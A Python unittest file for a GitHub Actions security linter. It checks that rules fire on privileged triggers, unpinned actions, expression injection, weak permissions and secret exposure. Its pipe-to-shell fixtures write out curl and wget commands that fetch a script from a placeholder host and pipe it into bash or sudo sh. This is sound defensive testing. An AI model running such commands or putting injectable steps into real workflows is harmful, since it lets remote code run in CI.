# SPDX-FileCopyrightText: 2026 Donovan Worrell
#
# SPDX-License-Identifier: Apache-2.0
# Catalyst-File-ID: urn:uuid:de792884-f0f7-4f06-8333-3356cc9e3568

"""Each workflow-lint rule fires on its bad case and stays quiet on the fixed one."""

import tempfile
import unittest
from pathlib import Path

from scripts.ci import workflow_security_lint as lint

SHA = "3d3c42e5aac5ba805825da76410c181273ba90b1"
HEADER = "name: t\non:\n  pull_request:\npermissions:\n  contents: read\n"


def job(steps: str, extra: str = "") -> str:
    return f"jobs:\n  j:\n    runs-on: ubuntu-latest\n{extra}    steps:\n{steps}"


class LintRuleTests(unittest.TestCase):
    def rules(self, body, severity="violation"):
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "w.yml"
            path.write_text(body, encoding="utf-8")
            return {f.rule for f in lint.lint(path) if f.severity == severity}

    def test_clean_workflow_passes(self):
        body = HEADER + job(f"      - uses: actions/checkout@{SHA}\n        with:\n          persist-credentials: false\n"
                            "      - run: echo \"$TITLE\"\n        env:\n          TITLE: ${{ github.event.pull_request.title }}\n")
        self.assertEqual(self.rules(body), set())
        self.assertEqual(self.rules(body, "advisory"), set())

    def test_privileged_triggers(self):
        for trigger in ("pull_request_target", "workflow_run"):
            with self.subTest(trigger=trigger):
                body = f"on:\n  {trigger}:\npermissions:\n  contents: read\n" + job("      - run: true\n")
                self.assertIn("privileged-trigger", self.rules(body))

    def test_unpinned_actions(self):
        for ref in ("actions/checkout@v4", "actions/checkout@main", "evil/action@" + SHA[:7]):
            with self.subTest(ref=ref):
                self.assertIn("unpinned-action", self.rules(HEADER + job(f"      - uses: {ref}\n")))
        reusable = HEADER + "jobs:\n  r:\n    uses: dlworrell/AEMS/.github/workflows/x.yml@main\n"
        self.assertIn("unpinned-action", self.rules(reusable))
        self.assertEqual(self.rules(HEADER + job("      - uses: ./local/action\n")), set())

    def test_expression_injection_in_run(self):
        # Contexts an attacker controls: titles, bodies, branch names, comments, inputs.
        for context in ("github.event.pull_request.title", "github.event.issue.body", "github.head_ref",
                        "github.event.comment.body", "github.event.pull_request.head.ref",
                        "inputs.version", "github.event.commits[0].message"):
            with self.subTest(context=context):
                body = HEADER + job(f"      - run: echo \"${{{{ {context} }}}}\"\n")
                self.assertIn("expression-injection", self.rules(body))
        safe = HEADER + job("      - run: git diff ${{ github.event.pull_request.base.sha }}\n")
        self.assertNotIn("expression-injection", self.rules(safe))

    def test_permissions(self):
        self.assertIn("missing-permissions", self.rules("on: push\n" + job("      - run: true\n")))
        self.assertIn("missing-permissions", self.rules("on: push\npermissions: write-all\n" + job("      - run: true\n")))

    def test_pipe_to_shell(self):
        for script in ("curl -fsSL https://x.example/i.sh | bash", "wget -qO- https://x.example/i | sudo sh"):
            with self.subTest(script=script):
                self.assertIn("pipe-to-shell", self.rules(HEADER + job(f"      - run: {script}\n")))

    def test_advisories(self):
        body = HEADER + job(f"      - uses: actions/checkout@{SHA}\n      - run: echo ${{{{ secrets.DEPLOY_KEY }}}} > /dev/null\n")
        self.assertEqual(self.rules(body, "advisory"), {"persisted-credentials", "pr-secrets"})
        gated = HEADER + job("      - run: true\n        env:\n          K: ${{ secrets.K }}\n",
                             "    if: github.event_name != 'pull_request'\n")
        self.assertNotIn("pr-secrets", self.rules(gated, "advisory"))


class RepositoryWorkflowTests(unittest.TestCase):
    def test_repository_workflows_have_no_violations(self):
        paths = sorted((lint.REPO / ".github" / "workflows").glob("*.y*ml"))
        self.assertTrue(paths)
        bad = [f for path in paths for f in lint.lint(path) if f.severity in ("violation", "indeterminate")]
        self.assertEqual(bad, [], "\n".join(f"{f.rule} {f.where}: {f.detail}" for f in bad))


if __name__ == "__main__":
    unittest.main()
